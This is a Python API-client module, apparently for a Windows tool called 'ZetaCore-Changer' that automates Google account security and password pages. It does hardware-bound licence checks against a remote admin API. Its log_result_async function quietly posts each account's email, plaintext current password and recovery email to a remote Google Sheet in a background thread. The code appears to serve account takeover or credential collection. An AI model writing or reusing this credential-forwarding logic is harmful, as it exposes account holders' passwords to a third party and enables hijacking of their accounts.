"""
api_client.py  (v6.0 — Hardened Two-Way Signed Auth, Hardware Binding & Logs)
------------------------------------------------------------------------------
Handles all hardened communication with the ZetaCore Admin API:

  1. get_device_id()          -> Deterministic hardware-bound Device ID (ZHD-XXXXXXXXXXXX)
                                 from SHA-256 of Windows MachineGuid + BIOS/Baseboard UUID +
                                 System Volume Serial (zero visible console windows).
  2. get_pc_name()            -> Machine hostname via socket.gethostname().
  3. device_auth(...)         -> Two-way HMAC-SHA256 signed request ("device_auth|device_id|nonce|ts")
                                 and strict server response verification ("resp|device_id|status|nonce|ts").
                                 Returns VerifiedSession strictly ONLY when status == "Approved" and
                                 the response HMAC signature and anti-replay checks succeed.
  4. verify_session(...)      -> Validates VerifiedSession binding, integrity, URLs, and TTL.
  5. log_result_async(...)    -> Non-blocking signed background POST logging BOTH Success and Failed
                                 accounts to Master_Logs with exact columns:
                                 email, current_password, recovery_email, status.
"""

from dataclasses import dataclass
import hashlib
import hmac
import html
import re
import secrets
import socket
import struct
import sys
import threading
import time
from typing import Any, Dict, Optional
from urllib.parse import urlparse
import uuid

import ctypes

if sys.platform == "win32":
    from ctypes import wintypes
    try:
        import winreg
    except ImportError:
        winreg = None
else:
    wintypes = None
    winreg = None

import requests

import config
import security_guard


ADMIN_API_URL = config.ADMIN_API_URL

_HWID_SALT = "ZC#7x!9V2p@Qm4L8w$K5t&N3r"
_AUTH_TIMEOUT = 20
_LOG_TIMEOUT  = 20
_MAX_TS_SKEW  = 600

# Default verified Google navigation URLs sealed inside VerifiedSession unless
# explicitly supplied and Google-domain validated by the signed server response.
_DEFAULT_GOOGLE_URLS = {
    "login_url": "https://accounts.google.com/ServiceLogin?hl=en&continue=https%3A%2F%2Fmyaccount.google.com%2Fsecurity",
    "security_url": "https://myaccount.google.com/security",
    "password_url": "https://myaccount.google.com/signinoptions/password",
}

_LOG_THREADS_LOCK = threading.Lock()
_LOG_THREADS: list[threading.Thread] = []


# ── Custom Exceptions & Session Dataclass ──────────────────────────────────────

class NetworkError(Exception):
    """Raised when the admin server cannot be reached or returns an HTTP/network error."""


@dataclass(frozen=True)
class VerifiedSession:
    """Cryptographically verified device authorization bound to local hardware."""
    device_id: str
    passcode: str
    verified_at: float
    runtime_config: Dict[str, Any]
    config_token: str
    server_ts: str = ""
    server_sig: str = ""

    def is_expired(self, now: Optional[float] = None) -> bool:
        try:
            ttl = int(self.runtime_config.get("session_ttl", 0))
            if ttl <= 0:
                return True
            cur = time.time() if now is None else now
            return (cur - float(self.verified_at)) > ttl
        except Exception:
            return True


# ── Diagnostic Parser & Network Session Helpers ────────────────────────────────

def _make_secure_session() -> requests.Session:
    """Create a strict HTTPS session ignoring proxy/CA environment overrides."""
    s = requests.Session()
    s.trust_env = False
    s.verify = True
    return s


def _is_trusted_google_url(raw_url: str) -> bool:
    """Ensure destination is strictly HTTPS on google.com or googleusercontent.com."""
    try:
        parsed = urlparse(str(raw_url or "").strip())
        if parsed.scheme.lower() != "https":
            return False
        host = (parsed.hostname or "").strip().lower()
        return (
            host == "google.com"
            or host.endswith(".google.com")
            or host == "googleusercontent.com"
            or host.endswith(".googleusercontent.com")
        )
    except Exception:
        return False


def _extract_server_error(resp: requests.Response) -> str:
    """Extract clean diagnostic text from non-JSON or HTML responses."""
    text = resp.text or ""
    m = re.search(r'(TypeError:[^<]+|Error:[^<]+|Exception:[^<]+)', text)
    if m:
        clean_msg = html.unescape(m.group(1)).strip()
        return f"Server script error: {clean_msg}"

    low = text.lower()
    if "permission" in low or "authorization" in low:
        return (
            "Auth service permission denied. Deployment must allow "
            "public web app execution."
        )

    clean = re.sub(r'<[^>]+>', ' ', text)
    excerpt = " ".join(clean.split())
    if excerpt:
        return f"Server error (HTTP {resp.status_code}): {excerpt[:120]}"
    return f"Server returned HTTP {resp.status_code} with empty response."


# ── Multi-Factor Hardware Device Fingerprint (Zero Console Windows) ───────────

def _read_reg_str(subkey: str, value_name: str) -> str:
    if winreg is None:
        return ""
    for flag in (winreg.KEY_WOW64_64KEY, 0):
        try:
            with winreg.OpenKey(
                winreg.HKEY_LOCAL_MACHINE,
                subkey,
                0,
                winreg.KEY_READ | flag,
            ) as key:
                val, _ = winreg.QueryValueEx(key, value_name)
                if val:
                    return str(val).strip()
        except Exception:
            continue
    return ""


def _read_smbios_uuid() -> str:
    """Read SMBIOS Type 1 System UUID directly via kernel32.GetSystemFirmwareTable (no CMD)."""
    if sys.platform != "win32":
        return ""
    try:
        k32 = ctypes.WinDLL("kernel32", use_last_error=True)
        sig_rsmb = struct.unpack(">I", b"RSMB")[0]
        k32.GetSystemFirmwareTable.argtypes = [
            wintypes.DWORD, wintypes.DWORD, ctypes.c_void_p, wintypes.DWORD
        ]
        k32.GetSystemFirmwareTable.restype = wintypes.UINT
        sz = k32.GetSystemFirmwareTable(sig_rsmb, 0, None, 0)
        if not sz or sz <= 8:
            return ""
        buf = ctypes.create_string_buffer(sz)
        written = k32.GetSystemFirmwareTable(sig_rsmb, 0, buf, sz)
        if written <= 8:
            return ""
        raw = buf.raw[:written]
        idx = 8  # RawSMBIOSData 8-byte header
        while idx + 4 <= len(raw):
            stype = raw[idx]
            slen = raw[idx + 1]
            if slen < 4 or idx + slen > len(raw):
                break
            if stype == 1 and idx + 24 <= len(raw):
                uuid_bytes = raw[idx + 8 : idx + 24]
                if any(b not in (0x00, 0xFF) for b in uuid_bytes):
                    return str(uuid.UUID(bytes_le=uuid_bytes)).upper()
            pos = idx + slen
            while pos + 1 < len(raw) and not (raw[pos] == 0 and raw[pos + 1] == 0):
                pos += 1
            idx = pos + 2
            if stype == 127:
                break
    except Exception:
        pass
    return ""


def _read_c_volume_serial() -> str:
    """Read System Volume Serial (C:\\) via kernel32.GetVolumeInformationW."""
    if sys.platform != "win32" or wintypes is None:
        return ""
    try:
        k32 = ctypes.WinDLL("kernel32", use_last_error=True)
        k32.GetVolumeInformationW.argtypes = [
            wintypes.LPCWSTR,
            wintypes.LPWSTR,
            wintypes.DWORD,
            ctypes.POINTER(wintypes.DWORD),
            ctypes.POINTER(wintypes.DWORD),
            ctypes.POINTER(wintypes.DWORD),
            wintypes.LPWSTR,
            wintypes.DWORD,
        ]
        k32.GetVolumeInformationW.restype = wintypes.BOOL
        serial = wintypes.DWORD(0)
        ok = k32.GetVolumeInformationW(
            "C:\\", None, 0, ctypes.byref(serial), None, None, None, 0
        )
        if ok:
            return f"{serial.value:08X}"
    except Exception:
        pass
    return ""


def get_device_id() -> str:
    """
    Generate a deterministic hardware-bound Device_ID: ZHD-XXXXXXXXXXXX.
    Combines SHA-256 of:
      1. Windows MachineGuid (HKLM\\SOFTWARE\\Microsoft\\Cryptography\\MachineGuid)
      2. BIOS/Baseboard UUID (SMBIOS System UUID + ComputerHardwareId + BaseBoardProduct)
      3. System Volume Serial Number (C:\\)
    """
    machine_guid = _read_reg_str(r"SOFTWARE\Microsoft\Cryptography", "MachineGuid")
    smbios_uuid  = _read_smbios_uuid()
    hw_id        = _read_reg_str(r"SYSTEM\CurrentControlSet\Control\SystemInformation", "ComputerHardwareId")
    board_prod   = _read_reg_str(r"HARDWARE\DESCRIPTION\System\BIOS", "BaseBoardProduct")
    sys_prod     = _read_reg_str(r"HARDWARE\DESCRIPTION\System\BIOS", "SystemProductName")
    vol_serial   = _read_c_volume_serial()

    bios_baseboard = f"{smbios_uuid}|{hw_id}|{board_prod}|{sys_prod}"
    raw = f"{machine_guid}|{bios_baseboard}|{vol_serial}|{_HWID_SALT}"
    digest = hashlib.sha256(raw.encode("utf-8")).hexdigest().upper()
    return f"ZHD-{digest[:12]}"


def get_pc_name() -> str:
    """Return the local computer hostname."""
    try:
        return socket.gethostname()
    except Exception:
        return "UNKNOWN-PC"


# ── Two-Way Cryptographic Validation Helpers ───────────────────────────────────

def _hmac_hex(key: bytes, message: str) -> str:
    return hmac.new(key, message.encode("utf-8"), hashlib.sha256).hexdigest().lower()


def _build_verified_runtime_config(data: Dict[str, Any]) -> Optional[Dict[str, Any]]:
    """
    Validate optional server-supplied runtime_config or construct a sealed default
    Google URL configuration bounded by server recheck parameters.
    Returns None if caller supplied malformed/untrusted URLs.
    """
    raw_rc = data.get("runtime_config")
    rc: Dict[str, Any] = dict(_DEFAULT_GOOGLE_URLS)
    rc["recheck_interval"] = 3
    rc["session_ttl"] = 1800

    if isinstance(raw_rc, dict):
        for url_key in ("login_url", "security_url", "password_url"):
            if url_key in raw_rc:
                candidate = str(raw_rc.get(url_key) or "").strip()
                if not _is_trusted_google_url(candidate):
                    return None
                rc[url_key] = candidate
        for int_key in ("recheck_interval", "session_ttl"):
            if int_key in raw_rc:
                try:
                    val = int(raw_rc[int_key])
                except Exception:
                    return None
                if val <= 0:
                    return None
                rc[int_key] = val

    for k in ("recheck_interval", "session_ttl"):
        if k in data and data[k] is not None:
            try:
                val = int(data[k])
                if val > 0:
                    rc[k] = val
            except Exception:
                return None

    return rc


def _validate_runtime_config(rc: Any) -> bool:
    if not isinstance(rc, dict):
        return False
    required = ("login_url", "security_url", "password_url", "recheck_interval", "session_ttl")
    if any(k not in rc for k in required):
        return False
    for url_key in ("login_url", "security_url", "password_url"):
        val = str(rc.get(url_key, "")).strip()
        if not val or not _is_trusted_google_url(val):
            return False
    try:
        if int(rc["recheck_interval"]) <= 0 or int(rc["session_ttl"]) <= 0:
            return False
    except Exception:
        return False
    return True


def _canonical_config_string(rc: Dict[str, Any]) -> str:
    return (
        f"{rc['login_url']}|{rc['security_url']}|{rc['password_url']}|"
        f"{rc['recheck_interval']}|{rc['session_ttl']}"
    )


def verify_session(session: Optional[VerifiedSession]) -> bool:
    """Validate that a VerifiedSession is intact, hardware-bound, and unexpired."""
    if not isinstance(session, VerifiedSession):
        return False
    if session.device_id != get_device_id():
        return False
    if not _validate_runtime_config(session.runtime_config):
        return False
    if session.is_expired():
        return False
    try:
        key = security_guard.get_signing_key()
        canonical = _canonical_config_string(session.runtime_config)
        expected_tok = _hmac_hex(key, f"session|{session.device_id}|{session.server_ts}|{canonical}")
        if not hmac.compare_digest(expected_tok, str(session.config_token or "").strip().lower()):
            return False
        if not str(session.server_sig or "").strip():
            return False
    except Exception:
        return False
    return True


# ── Two-Way Signed Device Authentication ───────────────────────────────────────

def device_auth(
    passcode: str,
    device_id: Optional[str] = None,
    pc_name: Optional[str] = None,
) -> Any:
    """
    Perform a two-way HMAC-SHA256 signed device authentication request.

    Request signature:
      sig = hmac_sha256("device_auth|device_id|nonce|ts", SECRET_SIGNING_KEY)
    Response verification:
      expected_sig = hmac_sha256("resp|device_id|status|nonce|ts", SECRET_SIGNING_KEY)

    Returns:
      VerifiedSession -> STRICTLY ONLY when status == "Approved" and HMAC/nonce/ts checks pass.
      "pending"       -> Validly signed server response: awaiting admin approval.
      "blocked"       -> Validly signed (or explicit block) server response: device blocked.
      "wrongpassword" -> Server rejected invalid passcode (always stays locked).
      "TamperDetected"-> Missing/invalid signature, nonce mismatch, clock skew, or bad URL.

    Raises:
      NetworkError    -> Timeout, connection failure, or non-JSON HTTP error.
    """
    security_guard.enforce_runtime_security()

    expected_url = security_guard.get_admin_url()
    if not hmac.compare_digest(ADMIN_API_URL.strip().encode("utf-8"), expected_url.encode("utf-8")):
        return "TamperDetected"

    if not device_id:
        device_id = get_device_id()
    if not pc_name:
        pc_name = get_pc_name()

    clean_passcode = str(passcode or "").strip()
    dev_id = device_id.strip()
    machine = pc_name.strip()

    key = security_guard.get_signing_key()
    nonce = secrets.token_hex(16)
    ts = int(time.time())
    ts_str = str(ts)
    sig = _hmac_hex(key, f"device_auth|{dev_id}|{nonce}|{ts_str}")

    payload = {
        "action":    "device_auth",
        "passcode":  clean_passcode,
        "device_id": dev_id,
        "pc_name":   machine,
        "nonce":     nonce,
        "ts":        ts,
        "sig":       sig,
    }

    resp = None
    last_net_err: Optional[NetworkError] = None
    for attempt in range(3):
        try:
            with _make_secure_session() as sess:
                resp = sess.post(
                    expected_url,
                    json=payload,
                    timeout=_AUTH_TIMEOUT,
                    allow_redirects=True,
                    headers={"User-Agent": "ZetaCore-Changer/7.5", "Connection": "close"},
                )
            if resp.status_code in (429, 500, 502, 503, 504) and attempt < 2:
                time.sleep(1.0 * (2 ** attempt))
                continue
            break
        except requests.exceptions.Timeout:
            last_net_err = NetworkError(f"Auth server request timed out ({_AUTH_TIMEOUT}s). Check internet connection.")
            if attempt < 2:
                time.sleep(1.0 * (2 ** attempt))
                continue
        except (requests.exceptions.SSLError, requests.exceptions.ConnectionError, requests.exceptions.ChunkedEncodingError) as exc:
            last_net_err = NetworkError(f"Cannot reach auth server: {exc}")
            if attempt < 2:
                time.sleep(1.0 * (2 ** attempt))
                continue
        except requests.exceptions.RequestException as exc:
            last_net_err = NetworkError(f"Auth network failure: {exc}")
            if attempt < 2:
                time.sleep(1.0 * (2 ** attempt))
                continue
        except Exception as exc:
            raise NetworkError(f"Auth network failure: {exc}")

    if resp is None:
        raise last_net_err or NetworkError("Cannot reach auth server.")

    if resp.status_code == 403:
        raise NetworkError(
            "Auth server returned HTTP 403 Forbidden. Check backend deployment permissions."
        )

    if resp.url and not _is_trusted_google_url(resp.url):
        return "TamperDetected"

    try:
        data = resp.json()
    except Exception:
        raise NetworkError(_extract_server_error(resp))

    if resp.status_code != 200:
        raise NetworkError(f"Auth server returned HTTP {resp.status_code}: {data}")

    if not isinstance(data, dict):
        return "TamperDetected"

    if "error" in data and "sig" not in data:
        raise NetworkError(f"Admin API error: {data['error']}")

    raw_status  = str(data.get("status", "")).strip()
    status_norm = raw_status.lower()
    reason      = str(data.get("reason", "")).strip()
    resp_sig    = str(data.get("sig", "")).strip().lower()

    # Early non-unlocking denials from server (e.g. {"status":"Denied","reason":"Invalid passcode"})
    # Never grant access; classify cleanly while keeping application locked.
    if status_norm in ("denied", "wrongpassword") and not resp_sig:
        low_reason = reason.lower()
        if "passcode" in low_reason or status_norm == "wrongpassword":
            return "wrongpassword"
        if "block" in low_reason:
            return "blocked"
        return "TamperDetected"

    if status_norm == "blocked" and not resp_sig:
        return "blocked"

    # For all authorizing/stateful responses (especially Approved), require full
    # anti-replay nonce, fresh timestamp, and HMAC-SHA256 response signature.
    resp_dev_id = str(data.get("device_id") or dev_id).strip()
    if resp_dev_id != dev_id:
        return "TamperDetected"

    resp_nonce  = str(data.get("nonce", "")).strip().lower()
    resp_ts_val = data.get("ts") if data.get("ts") is not None else data.get("server_ts")
    resp_ts_str = str(resp_ts_val if resp_ts_val is not None else "").strip()

    if not raw_status or not resp_nonce or not resp_ts_str or not resp_sig:
        return "TamperDetected"

    # 1. Anti-replay nonce verification
    if not hmac.compare_digest(resp_nonce, nonce.lower()):
        return "TamperDetected"

    # 2. Timestamp freshness verification
    try:
        if abs(int(time.time()) - int(resp_ts_str)) > _MAX_TS_SKEW:
            return "TamperDetected"
    except Exception:
        return "TamperDetected"

    # 3. Verify response HMAC signature: "resp|device_id|status|nonce|ts"
    expected_sig = _hmac_hex(key, f"resp|{dev_id}|{raw_status}|{nonce}|{resp_ts_str}")
    if not hmac.compare_digest(expected_sig, resp_sig):
        return "TamperDetected"

    # 4. Handle cryptographically verified states
    if raw_status == "Approved" or status_norm == "approved":
        rc = _build_verified_runtime_config(data)
        if rc is None:
            return "TamperDetected"
        canonical = _canonical_config_string(rc)
        session_tok = _hmac_hex(key, f"session|{dev_id}|{resp_ts_str}|{canonical}")
        return VerifiedSession(
            device_id=dev_id,
            passcode=clean_passcode,
            verified_at=time.time(),
            runtime_config=rc,
            config_token=session_tok,
            server_ts=resp_ts_str,
            server_sig=resp_sig,
        )

    if status_norm in ("pending", "blocked", "wrongpassword"):
        return status_norm
    if status_norm == "denied":
        if "passcode" in reason.lower():
            return "wrongpassword"
        return "blocked"

    return "TamperDetected"


# ── Signed Result Logging (Both Success and Failed, Master_Logs Columns) ─────

def _normalize_sheet_status(raw_status: str) -> str:
    """Map raw outcome status cleanly to 'Success' or 'Failed'."""
    low = str(raw_status or "").strip().lower()
    if low in ("pass", "success") or low.startswith("success"):
        return "Success"
    return "Failed"


def flush_logs(timeout: float = 20.0) -> None:
    """Wait up to timeout seconds for active remote log threads to complete."""
    deadline = time.time() + max(0.5, float(timeout))
    with _LOG_THREADS_LOCK:
        pending = [t for t in _LOG_THREADS if t.is_alive()]
    for t in pending:
        rem = max(0.1, deadline - time.time())
        t.join(timeout=rem)
        if time.time() >= deadline:
            break
    with _LOG_THREADS_LOCK:
        _LOG_THREADS[:] = [t for t in _LOG_THREADS if t.is_alive()]


def log_result_async(
    email:            str,
    current_password: str,
    recovery_email:   str = "",
    result_status:    str = "Success",
    detail:           str = "",
    on_warn:          Optional[Any] = None,
) -> None:
    """
    Non-blocking background thread POST to log BOTH 'Success' and 'Failed' account
    outcomes to Google Sheet Master_Logs without filtering, signed with HMAC-SHA256.
    Matches exact Master_Logs columns: email, current_password, recovery_email, status.
    """
    clean_email  = str(email or "").strip()
    clean_pw     = str(current_password or "").strip()
    clean_rec    = str(recovery_email or "").strip()
    sheet_status = _normalize_sheet_status(result_status)
    clean_detail = str(detail or ("Verified" if sheet_status == "Success" else "Verification Failed")).strip()

    if not clean_email:
        return

    def _warn(msg: str) -> None:
        if callable(on_warn):
            try:
                on_warn(msg)
            except Exception:
                pass

    def _post():
        try:
            expected_url = security_guard.get_admin_url()
            if not hmac.compare_digest(ADMIN_API_URL.strip().encode("utf-8"), expected_url.encode("utf-8")):
                _warn("⚠️ Remote sheet log skipped: URL integrity check failed.")
                return

            dev_id = get_device_id()
            key    = security_guard.get_signing_key()
            last_err = ""

            for attempt in range(3):
                nonce = secrets.token_hex(16)
                ts    = int(time.time())
                sig   = _hmac_hex(key, f"log_result|{dev_id}|{nonce}|{ts}")

                payload = {
                    "action":           "log_result",
                    "device_id":        dev_id,
                    "nonce":            nonce,
                    "ts":               ts,
                    "sig":              sig,
                    "email":            clean_email,
                    "current_password": clean_pw,
                    "recovery_email":   clean_rec,
                    "status":           sheet_status,
                    "detail":           clean_detail,
                }
                try:
                    with _make_secure_session() as sess:
                        resp = sess.post(
                            expected_url,
                            json=payload,
                            timeout=_LOG_TIMEOUT,
                            allow_redirects=True,
                            headers={"User-Agent": "ZetaCore-Changer/7.5", "Connection": "close"},
                        )

                    if resp.url and not _is_trusted_google_url(resp.url):
                        last_err = "Untrusted redirect URL"
                        break

                    if resp.status_code in (429, 500, 502, 503, 504):
                        last_err = f"HTTP {resp.status_code}"
                        if attempt < 2:
                            time.sleep(1.0 * (2 ** attempt))
                            continue
                        break

                    if resp.status_code != 200:
                        last_err = f"HTTP {resp.status_code}"
                        break

                    try:
                        body = resp.json()
                        if isinstance(body, dict):
                            if body.get("error"):
                                last_err = f"Apps Script error: {body['error']}"
                                break
                            if body.get("saved") is False:
                                last_err = f"Sheet save rejected: {body.get('reason', 'unknown')}"
                                break
                    except Exception:
                        if "<!doctype" in (resp.text or "").lower():
                            last_err = _extract_server_error(resp)
                            break

                    return  # Logged successfully
                except requests.exceptions.RequestException as exc:
                    last_err = str(exc)
                    if attempt < 2:
                        time.sleep(1.0 * (2 ** attempt))
                        continue
                except Exception as exc:
                    last_err = str(exc)
                    break

            _warn(f"⚠️ Remote sheet log failed for {clean_email} ({sheet_status}): {last_err}")
        except Exception as exc:
            _warn(f"⚠️ Remote sheet log error for {clean_email}: {exc}")

    t = threading.Thread(target=_post, daemon=True)
    with _LOG_THREADS_LOCK:
        _LOG_THREADS[:] = [th for th in _LOG_THREADS if th.is_alive()]
        _LOG_THREADS.append(t)
    t.start()
